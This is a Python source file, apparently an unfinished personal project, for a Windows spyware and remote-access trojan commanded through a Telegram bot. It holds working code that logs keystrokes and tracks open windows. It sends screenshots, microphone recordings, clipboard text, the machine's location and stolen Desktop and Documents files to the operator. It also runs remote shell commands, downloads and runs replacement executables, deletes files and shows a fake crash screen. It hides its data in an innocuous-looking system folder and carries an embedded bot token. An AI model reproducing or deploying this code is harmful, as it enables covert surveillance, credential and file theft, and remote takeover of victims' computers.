import subprocess
import sys

# Daftar semua library yang dibutuhkan bot spy kamu
libraries = [
    'opencv-python', # cv2
    'requests',
    'pyautogui',
    'psutil',
    'pynput',
    'pyttsx3',
    'sounddevice',   # Library rekam suara
    'Pillow',
    'pycaw',
    'comtypes',
    'pywin32',
    'atexit',
]

def install_libraries():
    for lib in libraries:
        try:
            # Cek apakah library sudah ada
            if lib == 'opencv-python': import_name = 'cv2'
            elif lib == 'Pillow': import_name = 'PIL'
            elif lib == 'pywin32': import_name = 'win32api'
            else: import_name = lib
            
            __import__(import_name)
        except ImportError:
            print(f"[*] Library '{lib}' tidak ditemukan. Menginstal sekarang...")
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", lib])
                print(f"[+] '{lib}' berhasil diinstal!")
            except Exception as e:
                print(f"[!] Gagal menginstal {lib}: {e}")

if not getattr(sys, 'frozen', False):
    install_libraries()

# --- SEKARANG BARU IMPORT SEMUA SEPERTI BIASA ---
import cv2
import os
import pythoncom
import time
import requests
import pyautogui
import psutil
import threading
import winsound
import pyttsx3
import sounddevice as sd
from ctypes import cast, POINTER
from comtypes import CLSCTX_ALL
from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
import wave
import numpy as np
from datetime import datetime
from pynput import keyboard
import ctypes
import atexit
from PIL import Image, ImageTk
import tkinter as tk
import socket

# --- PATH & FOLDER CONFIGURATION ---
appdata_path = os.environ.get('APPDATA')
folder_name = os.path.join(appdata_path, "SystemLogs", "MediaCapture")
if not os.path.exists(folder_name):
    os.makedirs(folder_name)

# Unique PC identifier (auto-reads hostname or uses custom name if set)
custom_name_file = os.path.join(folder_name, "custom_name.txt")

# --- ANTI-ANALYSIS (DISABLED) ---
# def is_virtual_machine():
#     try:
#         raw_out = subprocess.check_output("wmic baseboard get manufacturer", shell=True).decode().lower()
#         vm_brands = ["virtualbox", "vmware", "qemu", "microsoft corporation"] 
#         for brand in vm_brands:
#             if brand in raw_out: return True
#     except: pass
#     return False

# if is_virtual_machine():
#     os._exit(0)

# --- SINGLE INSTANCE SYSTEM (Prevents double execution) ---
import win32event, win32api, winerror
mutex_name = "Global\\SPY_BOT_MUTEX_001_" + socket.gethostname()
mutex = win32event.CreateMutex(None, False, mutex_name)
if win32api.GetLastError() == winerror.ERROR_ALREADY_EXISTS:
    os._exit(0) # Jika sudah ada yang jalan, yang ini langsung mati

def get_bot_id():
    if os.path.exists(custom_name_file):
        with open(custom_name_file, "r") as f: 
            return f.read().strip().upper(), True
    return socket.gethostname().upper(), False

MY_HOSTNAME, IS_ACTIVATED = get_bot_id()

# Helper function to locate bundled files inside the EXE (PyInstaller compatibility)
def resource_path(relative_path):
    try:
        # PyInstaller creates a temporary folder and stores its path in _MEIPASS
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")
    return os.path.join(base_path, relative_path)

# --- CONFIGURATION (Credentials obfuscated) ---
import base64
def defus(t): return base64.b64decode(t).decode()

# Token: 8767006367:AAHdK4mTR4bHaB9D7H_FzfzO0iKg-3TMd5Q
# Chat ID: 7239447302
TOKEN = defus("WU9VUl9URUxFR1JBTV9CT1RfVE9LRU5fSU5fQkFTRTY0")
CHAT_ID = defus("WU9VUl9DSEFUX0lEX0lOX0JBU0U2NA==")

# --- CONTROL VARIABLES ---
fitur_kamera = False 
alarm_aktif = False

log_file = os.path.join(folder_name, "key_log.txt")
# File paths (using resource_path for EXE bundle compatibility)
path_suara = resource_path("alarm.wav")
path_joko = resource_path("joko.wav")
# Folder creation moved to the top of the script

# --- CLEAR OLD LOGS ---
if os.path.exists(log_file):
    try: os.remove(log_file)
    except: pass

# --- KEYLOGGER OPTIMIZED ---
key_buffer = ""
def save_log():
    global key_buffer
    if key_buffer:
        try:
            with open(log_file, "a") as f:
                f.write(key_buffer)
            key_buffer = ""
        except: pass

def on_press(key):
    global key_buffer
    try:
        if hasattr(key, 'char') and key.char is not None:
            key_buffer += key.char
        else:
            mapping = {"Key.space": " ", "Key.enter": "\n", "Key.backspace": "[BKSP]"}
            key_buffer += mapping.get(str(key), f" [{str(key).replace('Key.', '')}] ")
        
        if len(key_buffer) > 50: # Simpan ke disk setiap 50 karakter agar awet
            save_log()
    except: pass

threading.Thread(target=lambda: keyboard.Listener(on_press=on_press).start(), daemon=True).start()

# --- WINDOW MONITOR (Tahu apa yang dibuka korban) ---
last_active_window = ""
def monitor_window():
    global last_active_window
    import ctypes
    while True:
        try:
            hwnd = ctypes.windll.user32.GetForegroundWindow()
            length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
            buff = ctypes.create_unicode_buffer(length + 1)
            ctypes.windll.user32.GetWindowTextW(hwnd, buff, length + 1)
            active_window = buff.value
            
            if active_window != last_active_window and active_window != "":
                last_active_window = active_window
                # Opsional: Bisa kirim laporan ke Telegram setiap ganti jendela
                # kirim_pesan(f"👀 **Target Membuka:** `{active_window}`")
                pass
            time.sleep(3)
        except: pass

threading.Thread(target=monitor_window, daemon=True).start()

# --- ALARM SYSTEM (FIXED: instantly stoppable) ---
def jalankan_alarm():
    global alarm_aktif
    while alarm_aktif:
        if os.path.exists(path_suara):
            # Use SND_ASYNC to prevent blocking the main loop
            # SND_LOOP combined with SND_ASYNC plays endlessly without blocking
            winsound.PlaySound(path_suara, winsound.SND_FILENAME | winsound.SND_ASYNC | winsound.SND_LOOP)
            
            # Small inner loop to poll alarm state every 0.5 seconds
            while alarm_aktif:
                time.sleep(0.5)
            
            # If alarm_aktif becomes False, stop the sound here
            winsound.PlaySound(None, winsound.SND_PURGE)
        else:
            # If WAV file not found, fall back to system beep
            winsound.Beep(1000, 800)
            time.sleep(0.1)

# --- CORE TELEGRAM FUNCTIONS ---
def kirim_pesan(teks):
    try: requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", data={"chat_id": CHAT_ID, "text": teks, "parse_mode": "Markdown"})
    except: pass

def kirim_foto(file_path, caption):
    try:
        with open(file_path, "rb") as foto:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendPhoto", data={"chat_id": CHAT_ID, "caption": caption}, files={"photo": foto})
    except: pass

# --- AUTO-UPDATE SYSTEM ---
def cmd_update(url):
    try:
        kirim_pesan(f"🚀 **PROSES UPDATE DIMULAI...**\nSedang mengunduh file baru dari:\n{url}")
        
        # Download file baru
        new_exe_name = "update_new.exe"
        new_exe_path = os.path.join(os.path.dirname(sys.executable), new_exe_name)
        
        response = requests.get(url, stream=True)
        with open(new_exe_path, "wb") as f:
            for chunk in response.iter_content(chunk_size=8192):
                if chunk: f.write(chunk)
        
        kirim_pesan("✅ **Download Selesai!**\nSistem akan melakukan swap file dan restart dalam 5 detik...")
        time.sleep(3)
        
        current_exe = sys.executable
        # Perintah ajaib untuk swap file EXE yang sedang berjalan
        # timeout -> hapus yang lama -> rename yang baru -> jalankan yang baru
        cmd = f'timeout /t 5 > nul & del /f /q "{current_exe}" & rename "{new_exe_path}" "{os.path.basename(current_exe)}" & start "" "{current_exe}"'
        subprocess.Popen(cmd, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ **Gagal Update:** {e}")

# --- HEARTBEAT SYSTEM (hourly status report) ---
def heartbeat_loop():
    while True:
        try:
            # Wait 1 hour (3600 seconds)
            time.sleep(3600)
            if IS_ACTIVATED:
                status_pesan = f"🟢 **LAPORAN RUTIN**\n━━━━━━━━━━━━━━━\nPC: `[{MY_HOSTNAME}]` melaporkan status ONLINE.\nSemua sistem aman, Bos! 🫡"
                kirim_pesan(status_pesan)
        except:
            pass

threading.Thread(target=heartbeat_loop, daemon=True).start()

def cmd_start(targeted=False):
    waktu_skrg = datetime.now().strftime('%H:%M:%S')
    tanggal_skrg = datetime.now().strftime('%d %b %Y')
    
    path_foto_menu = resource_path("banner.png") 
    
    # Button prefix for PC-specific menu targeting
    prefix = f"{MY_HOSTNAME}|" if targeted else ""

    menu_teks = (
        f"🚀 <b>SPY BOT SYSTEM: ONLINE</b>\n"
        f"💻 <b>TARGET ID: {MY_HOSTNAME}</b>\n"
        f"👾 <a href='https://www.instagram.com/mhmyl_'>Instagram Developer</a>\n"
        f"────────────────\n"
        f"👤 <b>User:</b> Mikhayl\n"
        f"📅 <b>Date:</b> {tanggal_skrg}\n"
        f"⏰ <b>Time:</b> {waktu_skrg}\n"
        f"────────────────\n\n"
        
        f"👁️‍🗨️ <b>MONITORING</b>\n"
        f"📸 /screenshot — <i>Layar</i>\n"
        f"📹 /dekam — <i>Sadap Kamera</i>\n"
        f"🎤 /dengar — <i>Sadap Suara</i>\n"
        f"📝 /log — <i>Keylogger</i>\n"
        f"-------------\n"
        f"💻 <b>SYSTEM CONTROL</b>\n"
        f"📊 /spec — <i>Info Hardware</i>\n"
        f"📜 <code>/fullspec</code> — <i>Spek Lengkap (.txt)</i>\n"
        f"📶 /wifi — <i>Scan WiFi</i>\n"
        f"-------------\n"
        f"⚙️ <b>CONFIG</b>\n"
        f"🏷️ <code>/rename</code> (nama) — <i>Ganti Nama PC</i>\n"
        f"💀 <code>/cleanbot</code> — <i>Hapus Total Bot</i>\n"
        f"-------------\n"
        f"📂 <b>FILE EXPLORER</b>\n"
        f"📂 <code>/ls</code> (folder) — <i>Lihat File</i>\n"
        f"📥 <code>/download</code> (path) — <i>Ambil File</i>\n"
        f"-------------\n"
        f"🎭 <b>INTERACTION</b>\n"
        f"🗣️ <code>/say</code> (teks) — <i>Bicara</i>\n"
        f"💬 <code>/popup</code> (teks) — <i>Pesan Peringatan</i>\n"
        f"🌐 <code>/web</code> (link) — <i>Buka Link</i>\n"
        f"🚨 /alarm - <i>Alarm Anti-Maling</i>\n"
        f"-------------\n"
        f"🛡️ <b>SECURITY & POWER</b>\n"
        f"📍 /locate — <i>Cek Lokasi</i>\n"
        f"📋 /clip - <i>Sadap Clipboard</i>\n"
        f"💀 /shutdown — <i>Matikan Komputer</i>\n"
        f"───────────────\n"
        f"📌 <i>Pilih perintah untuk mengontrol</i>\n"
    )

    keyboard = {
        "inline_keyboard": [
            [{"text": "📸 Screenshot", "callback_data": f"{prefix}/screenshot"}, {"text": "📹 Scan Gerak", "callback_data": f"{prefix}/dekam"}],
            [{"text": "🎤 Sadap Suara", "callback_data": f"{prefix}/dengar"}, {"text": "📝 Ambil Log", "callback_data": f"{prefix}/log"}],
            [{"text": "📋 Clipboard", "callback_data": f"{prefix}/clip"}, {"text": "📊 Spec", "callback_data": f"{prefix}/spec"}],
            [{"text": "📂 List C:\\", "callback_data": f"{prefix}/ls C:\\"}],
            [{"text": "🚨 Alarm", "callback_data": f"{prefix}/alarm"}, {"text": "📍 Lokasi", "callback_data": f"{prefix}/locate"}],
            [{"text": "💀 Mati", "callback_data": f"{prefix}/botoff"}]
        ]
    }

    import json
    if os.path.exists(path_foto_menu):
        try:
            with open(path_foto_menu, "rb") as foto:
                # 1. Send banner photo without caption
                res_photo = requests.post(f"https://api.telegram.org/bot{TOKEN}/sendPhoto", 
                                          data={"chat_id": CHAT_ID}, files={"photo": foto}).json()
                if not res_photo.get("ok"): print(f"[!] Error kirim foto: {res_photo.get('description', 'Unknown error')}")
        except Exception as e:
            pass

    # 2. Send text message with inline keyboard buttons
    res = requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                        data={"chat_id": CHAT_ID, "text": menu_teks, "parse_mode": "HTML", "reply_markup": json.dumps(keyboard)}).json()
    if not res.get("ok"): print(f"[!] Error kirim teks: {res.get('description', 'Unknown error')}")

def cmd_screenshot():
    path_ss = os.path.join(folder_name, "temp_ss.png")
    pyautogui.screenshot(path_ss)
    kirim_foto(path_ss, f"🖥️ Screenshot\nJam: {datetime.now().strftime('%H:%M:%S')}")
    os.remove(path_ss)

def cmd_battery():
    bat = psutil.sensors_battery()
    kirim_pesan(f"🔋 Baterai: {bat.percent}% ({'Dicas' if bat.power_plugged else 'Baterai'})")

def cmd_log():
    save_log() # Ensure buffer is flushed before sending
    if os.path.exists(log_file):
        with open(log_file, "rb") as f:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": f})
    else: kirim_pesan("❌ Log masih kosong.")

def cmd_dekam():
    global fitur_kamera
    fitur_kamera = not fitur_kamera
    kirim_pesan(f"📸 Deteksi Kamera: {'AKTIF' if fitur_kamera else 'NONAKTIF'}")

def cmd_alarm():
    global alarm_aktif
    alarm_aktif = not alarm_aktif
    if alarm_aktif:
        threading.Thread(target=jalankan_alarm, daemon=True).start()
        kirim_pesan("🚨 Alarm Anti-Maling: NYALA 🔥")
    else:
        winsound.PlaySound(None, winsound.SND_PURGE)
        kirim_pesan("🚨 Alarm Anti-Maling: MATI 🤫")

def cmd_joko():
    if os.path.exists(path_joko):
        winsound.PlaySound(path_joko, winsound.SND_FILENAME | winsound.SND_ASYNC)
        kirim_pesan("🔊 Memutar suara kustom: **Joko**")
    else:
        kirim_pesan("❌ File suara kustom tidak ditemukan!")

def cmd_clip():
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        data = win32clipboard.GetClipboardData()
        win32clipboard.CloseClipboard()
        kirim_pesan(f"📋 **Isi Clipboard Terakhir:**\n`{data}`")
    except Exception as e:
        kirim_pesan("❌ Clipboard kosong atau tidak berisi teks.")

def cmd_locate():
    try:
        # Uses ip-api.com to get GPS coordinates from IP address
        response = requests.get("http://ip-api.com/json/").json()
        if response['status'] == 'success':
            lat = response['lat']
            lon = response['lon']
            kota = response['city']
            isp = response['isp']
            
            # Build Google Maps link from coordinates
            maps_link = f"https://www.google.com/maps?q={lat},{lon}"
            
            pesan = (
                f"📍 *Lokasi Perangkat Terdeteksi*\n"
                f"━━━━━━━━━━━━━━━\n"
                f"🏙️ **Kota:** {kota}\n"
                f"📡 **ISP:** {isp}\n"
                f"📍 **Koordinat:** `{lat}, {lon}`\n\n"
                f"🔗 [Buka di Google Maps]({maps_link})"
            )
            kirim_pesan(pesan)
        else:
            kirim_pesan("❌ Gagal mendapatkan lokasi perangkat.")
    except Exception as e:
        kirim_pesan(f"⚠️ Error saat melacak lokasi: {e}")

def cmd_say(teks):
    def bicara():
        try:
            # PENTING: Inisialisasi COM untuk Thread ini agar tidak Error
            pythoncom.CoInitialize()
            
            # Inisialisasi mesin suara
            engine = pyttsx3.init()
            
            # Mencari Voice ID Bahasa Indonesia secara otomatis
            voices = engine.getProperty('voices')
            id_indo = None
            
            for voice in voices:
                if "indonesian" in voice.name.lower() or "id_id" in voice.id.lower():
                    id_indo = voice.id
                    break
            
            if id_indo:
                engine.setProperty('voice', id_indo)
            
            engine.setProperty('rate', 160)
            engine.say(teks)
            engine.runAndWait()
            
            # Opsional: Uninitialize setelah selesai (kebersihan kode)
            # pythoncom.CoUninitialize() 
            
        except Exception as e:
            print(f"Error pada TTS: {e}")
            kirim_pesan(f"❌ Gagal bicara: {e}")

    threading.Thread(target=bicara, daemon=True).start()
    kirim_pesan(f"🗣️ Laptop sedang mengucapkan: _{teks}_")

def cmd_spec():
    ram = psutil.virtual_memory().percent
    cpu = psutil.cpu_percent(interval=1)
    kirim_pesan(f"📊 **Resource Laptop:**\n🧠 RAM: {ram}%\n⚡ CPU: {cpu}%")

import ctypes
def cmd_lock():
    kirim_pesan("🔒 Perintah kunci layar dikirim...")
    ctypes.windll.user32.LockWorkStation()

def cmd_shutdown():
    kirim_pesan("💀 **Perintah Shutdown Diterima.**\nMematikan sistem dalam 10 detik...")
    # Manually call farewell message to ensure it is sent before shutdown
    pesan_perpisahan()
    time.sleep(5) # 5-second delay to allow the message to reach Telegram servers
    os.system("shutdown /s /t 5")

def cmd_dengar():
    def rekam():
        fs = 44100
        seconds = 7
        kirim_pesan("🎤 *Menyadap suara sekitar selama 7 detik...*")
        try:
            rekaman = sd.rec(int(seconds * fs), samplerate=fs, channels=1)
            sd.wait()
            path_audio = resource_path("sadap.wav")
            
            # Save audio without Scipy to keep EXE size small
            with wave.open(path_audio, 'wb') as wf:
                wf.setnchannels(1)
                wf.setsampwidth(2) # 16-bit
                wf.setframerate(fs)
                # Convert data to the correct format for .wav files
                wf.writeframes((rekaman * 32767).astype(np.int16).tobytes())

            with open(path_audio, "rb") as audio:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendVoice", data={"chat_id": CHAT_ID}, files={"voice": audio})
            os.remove(path_audio)
        except Exception as e:
            kirim_pesan(f"❌ Gagal menyadap suara: {e}")
    threading.Thread(target=rekam, daemon=True).start()

# --- REMOTE FILE EXPLORER ---
def cmd_ls(path):
    try:
        if not path: path = "."
        files = os.listdir(path)
        daftar = "\n".join([f"{'📁' if os.path.isdir(os.path.join(path, f)) else '📄'} `{f}`" for f in files[:30]])
        kirim_pesan(f"📂 **Isi Folder:** `{path}`\n\n{daftar}\n\n_(Menampilkan 30 file pertama)_")
    except Exception as e:
        kirim_pesan(f"❌ Gagal akses folder: {e}")

def cmd_download(path):
    try:
        if os.path.exists(path):
            kirim_pesan(f"⏳ Sedang mengunduh `{os.path.basename(path)}`...")
            with open(path, "rb") as f:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": f})
        else:
            kirim_pesan("❌ File tidak ditemukan.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal ambil file: {e}")

def cmd_delete(path):
    try:
        if os.path.exists(path):
            if os.path.isdir(path):
                import shutil
                shutil.rmtree(path)
                kirim_pesan(f"🗑️ **Folder Berhasil Dihapus:**\n`{path}`")
            else:
                os.remove(path)
                kirim_pesan(f"🗑️ **File Berhasil Dihapus:**\n`{path}`")
        else:
            kirim_pesan("❌ File/Folder tidak ditemukan.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menghapus: {e}")

def cmd_addfile(file_id, file_name, destination_folder):
    def download_task():
        try:
            if not os.path.exists(destination_folder):
                os.makedirs(destination_folder)
            
            # Ambil file_path dari Telegram
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            if not file_info.get("ok"):
                kirim_pesan("❌ Gagal mendapatkan info file.")
                return
                
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            kirim_pesan(f"⏳ Sedang mengunduh file `{file_name}`...")
            
            file_data = requests.get(download_url).content
            final_path = os.path.join(destination_folder, file_name)
            
            with open(final_path, 'wb') as f:
                f.write(file_data)
                
            kirim_pesan(f"✅ **File Berhasil Diunduh!**\nTersimpan di:\n`{final_path}`")
        except Exception as e:
            kirim_pesan(f"❌ Gagal mengunduh file: {e}")

    threading.Thread(target=download_task, daemon=True).start()

# --- PREMIUM TROLL FEATURES ---
def cmd_screenrec(duration):
    def rekam():
        try:
            durasi = int(duration)
            kirim_pesan(f"🎥 Sedang merekam layar selama {durasi} detik...")
            import numpy as np
            from PIL import ImageGrab
            
            # Get screen resolution
            img = ImageGrab.grab()
            width, height = img.size
            fourcc = cv2.VideoWriter_fourcc(*'mp4v')
            path_video = os.path.join(folder_name, "screen_record.mp4")
            
            out = cv2.VideoWriter(path_video, fourcc, 10.0, (width, height))
            
            start_time = time.time()
            # 10 fps loop
            while time.time() - start_time < durasi:
                img = ImageGrab.grab()
                frame = cv2.cvtColor(np.array(img), cv2.COLOR_RGB2BGR)
                out.write(frame)
                time.sleep(0.1) # 10 FPS
                
            out.release()
            
            with open(path_video, "rb") as video:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendVideo", data={"chat_id": CHAT_ID}, files={"video": video})
            os.remove(path_video)
        except Exception as e:
            kirim_pesan(f"❌ Gagal merekam layar: {e}")
    threading.Thread(target=rekam, daemon=True).start()

def cmd_freeze(duration):
    def freeze_task():
        try:
            durasi = int(duration)
            kirim_pesan(f"🐀 Mouse & Keyboard target DIBEKUKAN selama {durasi} detik!")
            
            w, h = pyautogui.size()
            center_x, center_y = w // 2, h // 2
            start_time = time.time()
            
            # Mencegah input menggunakan listener dan memaksa cursor ke tengah
            def block_input(key):
                return False
                
            with keyboard.Listener(suppress=True) as listener:
                while time.time() - start_time < durasi:
                    pyautogui.moveTo(center_x, center_y, _pause=False)
                    time.sleep(0.01)
                    if time.time() - start_time >= durasi:
                        listener.stop()
                        break
            
            kirim_pesan(f"🔓 Efek beku telah usai.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal membekukan: {e}")
    threading.Thread(target=freeze_task, daemon=True).start()

def cmd_wallpaper(file_id):
    def ganti_wp():
        try:
            # Unduh gambar
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            if not file_info.get("ok"): return kirim_pesan("❌ Gagal mendapatkan info file.")
            
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            img_data = requests.get(download_url).content
            wp_path = os.path.join(folder_name, "troll_wallpaper.jpg")
            with open(wp_path, 'wb') as f:
                f.write(img_data)
                
            # Ganti Wallpaper Windows
            ctypes.windll.user32.SystemParametersInfoW(20, 0, os.path.abspath(wp_path), 3)
            kirim_pesan("🖼️ **Wallpaper Target Berhasil Diganti!**")
        except Exception as e:
            kirim_pesan(f"❌ Gagal mengganti wallpaper: {e}")
    threading.Thread(target=ganti_wp, daemon=True).start()

def cmd_volume(mode):
    try:
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = cast(interface, POINTER(IAudioEndpointVolume))
        
        if mode.lower() == "max":
            volume.SetMute(0, None)
            # Logarithmic scale, 0.0 is max
            volume.SetMasterVolumeLevelScalar(1.0, None) 
            kirim_pesan("🔊 **Volume Laptop Target DINAJAKKAN KE 100%!** (Mute dilepas)")
        elif mode.lower() == "mute":
            volume.SetMute(1, None)
            kirim_pesan("🔇 **Volume Laptop Target DIMUTE secara rahasia!**")
        else:
            kirim_pesan("❌ Format: /volume max atau /volume mute")
    except Exception as e:
        kirim_pesan(f"❌ Gagal atur volume: {e}")

def cmd_bsod():
    def show_bsod():
        bsod = tk.Tk()
        bsod.attributes("-fullscreen", True) # Fullscreen
        bsod.attributes("-topmost", True) # Paling atas
        bsod.config(bg="#0078D7", cursor="none") # Biru khas windows, hilangkan kursor
        
        # Override tombol close alt+f4
        def disable_event():
            pass
            
        bsod.protocol("WM_DELETE_WINDOW", disable_event)
        
        w_height = bsod.winfo_screenheight()
        w_width = bsod.winfo_screenwidth()
        
        frame = tk.Frame(bsod, bg="#0078D7", padx=w_width//8, pady=w_height//8)
        frame.pack(fill=tk.BOTH, expand=True)

        emoticon = tk.Label(frame, text=":(", font=("Segoe UI", 120), bg="#0078D7", fg="white")
        emoticon.pack(anchor="w")

        title = tk.Label(frame, text="\nYour PC ran into a problem and needs to restart. We're\njust collecting some error info, and then we'll restart for\nyou.", font=("Segoe UI", 24), bg="#0078D7", fg="white", justify="left")
        title.pack(anchor="w")

        percent = tk.Label(frame, text="\n0% complete", font=("Segoe UI", 24), bg="#0078D7", fg="white", justify="left")
        percent.pack(anchor="w")

        # Fake loading effect
        def update_percent(p):
            if p <= 100:
                percent.config(text=f"\n{p}% complete")
                # Animasi random delay
                bsod.after(np.random.randint(1000, 4000), update_percent, p + np.random.randint(5, 15))
            else:
                bsod.destroy()

        bsod.after(2000, update_percent, 5)
        bsod.mainloop()
        
    threading.Thread(target=show_bsod, daemon=True).start()
    kirim_pesan("😡 **LAYAR BIRU (BSOD) PALSU TENGAH DILUNCURKAN KE TARGET!**")

def cmd_steal(ekstensi):
    def do_steal():
        try:
            if not ekstensi.startswith("."): 
                ekst_fix = "." + ekstensi
            else:
                ekst_fix = ekstensi
                
            desktop = os.path.join(os.path.join(os.environ['USERPROFILE']), 'Desktop')
            docs = os.path.join(os.path.join(os.environ['USERPROFILE']), 'Documents')
            targets = [desktop, docs]
            
            found_files = []
            
            kirim_pesan(f"🕵️ Sedang mencari semua file `{ekst_fix}` di Desktop dan Documents...")
            
            for folder in targets:
                for root, dirs, files in os.walk(folder):
                    for file in files:
                        if file.lower().endswith(ekst_fix.lower()):
                            found_files.append(os.path.join(root, file))
                            if len(found_files) > 20: # Batasi agar gak terlalu lama ZIP-nya
                                break
                    if len(found_files) > 20:
                        break
                        
            if not found_files:
                return kirim_pesan(f"⭕ Tidak ada file `{ekst_fix}` yang ditemukan.")
                
            import zipfile
            zip_path = os.path.join(folder_name, f"STOLEN_{ekstensi.replace('.', '')}.zip")
            
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for file in found_files:
                    zipf.write(file, os.path.basename(file))
            
            kirim_pesan(f"✅ Ditemukan {len(found_files)} file! Sedang mengirim ke Anda...")
            
            with open(zip_path, "rb") as z:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": z})
            
            os.remove(zip_path)
            
        except Exception as e:
            kirim_pesan(f"❌ Gagal mencuri file: {e}")
            
    threading.Thread(target=do_steal, daemon=True).start()

tk_hidden = False
def cmd_hidetaskbar():
    global tk_hidden
    try:
        hwnd = ctypes.windll.user32.FindWindowW("Shell_traywnd", None)
        if not tk_hidden:
            ctypes.windll.user32.ShowWindow(hwnd, 0) # 0 = SW_HIDE
            tk_hidden = True
            kirim_pesan("🎭 **Taskbar Windows telah DILENYAPKAN!** (Gunakan command ini lagi untuk memunculkannya)")
        else:
            ctypes.windll.user32.ShowWindow(hwnd, 5) # 5 = SW_SHOW
            tk_hidden = False
            kirim_pesan("🎭 **Taskbar Windows dimunculkan kembali.**")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menyembunyikan taskbar: {e}")

# --- ULTIMATE TROLL FEATURES ---

def cmd_monitoff():
    try:
        # Mengirim pesan WM_SYSCOMMAND dengan SC_MONITORPOWER bernilai 2 (0x02) yang artinya DISPLAY OFF
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
        kirim_pesan("🖥️ **Blackout Layar Dieksekusi!**\nLayar target mati total secara fisik.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mematikan layar: {e}")

def cmd_crazymouse(duration):
    def crazy_routine():
        try:
            durasi = int(duration)
            kirim_pesan(f"🖱️ Mouse target mulai 'Kerasukan' selama {durasi} detik!")
            start_time = time.time()
            w, h = pyautogui.size()
            
            while time.time() - start_time < durasi:
                # Gerakan mouse ke posisi acak dalam layar
                rx, ry = np.random.randint(0, w), np.random.randint(0, h)
                try:
                    pyautogui.moveTo(rx, ry, duration=0.2, _pause=False)
                except pyautogui.FailSafeException:
                    pass
                time.sleep(0.1)
                
            kirim_pesan("🖱️ Efek kerasukan mouse telah usai.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal mengeksekusi crazymouse: {e}")
            
    threading.Thread(target=crazy_routine, daemon=True).start()

def cmd_eject():
    try:
        # Menggunakan mciSendStringW dari winmm.dll
        ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None)
        kirim_pesan("💿 **CD/DVD ROM Berhasil Dikeluarkan (Eject) secara Ghaib!**")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mengeluarkan CD/DVD ROM: {e}")

def cmd_spamkey(huruf, jumlah):
    def spamming():
        try:
            total = int(jumlah)
            kirim_pesan(f"⌨️ Men-spam tombol `{huruf}` sebanyak {total} kali...")
            
            for _ in range(total):
                pyautogui.press(huruf, _pause=False)
                time.sleep(0.05) # Jedaa super singkat
                
            kirim_pesan("⌨️ Spam keyboard selesai.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal spamming: {e}")
            
    threading.Thread(target=spamming, daemon=True).start()

def cmd_fakeupdate():
    try:
        # Buka website prank windows update secara full screen menggunakan browser default (biasanya Edge/Chrome)
        # Gunakan link fakeupdate.net
        url = "https://fakeupdate.net/win11/"
        webbrowser.open(url)
        kirim_pesan("🌐 **Fake Windows Update telah diinject!**\nTarget akan kepanikan mengira sedang ada update besar. *(Tips: Gabungkan dengan /freeze agar mereka tidak bisa keluar)*")
    except Exception as e:
        kirim_pesan(f"❌ Gagal buka fake update: {e}")

def cmd_playbeep():
    def beep_routine():
        kirim_pesan("🔊 Menyalakan dering bising MB (MotherBoard) selama beberapa detik...")
        try:
            for _ in range(15):
                freq = np.random.randint(1000, 3000) # Frekuensi mengganggu
                winsound.Beep(freq, 400)
                time.sleep(np.random.uniform(0.1, 0.5))
        except Exception as e:
             kirim_pesan(f"❌ Gagal menyalakan beep: {e}")
             
    threading.Thread(target=beep_routine, daemon=True).start()

# --- FITUR REMOTE SHELL (CMD) ---
def cmd_shell(command):
    try:
        # Menjalankan perintah secara background melalui subprocess
        # stderr=subprocess.STDOUT memastikan pesan error juga tertangkap
        output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL)
        result = output.decode('cp437', errors="replace") # Menggunakan cp437 agar karakter khusus CMD tidak pecah
        
        if not result.strip():
            result = "✅ Perintah berhasil dijalankan (Tidak ada output)."
            
        # Potong jika lebih dari limit Telegram (4096)
        if len(result) > 4000:
            result = result[:4000] + "\n\n... (Output terlalu panjang, dipotong) ..."
            
        kirim_pesan(f"💻 **Terminal Output:**\n`{result}`")
    except subprocess.CalledProcessError as e:
        error_out = e.output.decode('cp437', errors="replace")
        kirim_pesan(f"⚠️ **Error (Code {e.returncode}):**\n`{error_out}`")
    except Exception as e:
        kirim_pesan(f"❌ **Fatal Error:** `{e}`")

# --- FITUR RENAME & FULL SPEC ---
def cmd_rename(new_name):
    global MY_HOSTNAME
    try:
        with open(custom_name_file, "w") as f:
            f.write(new_name.strip().upper())
        lama = MY_HOSTNAME
        MY_HOSTNAME = new_name.strip().upper()
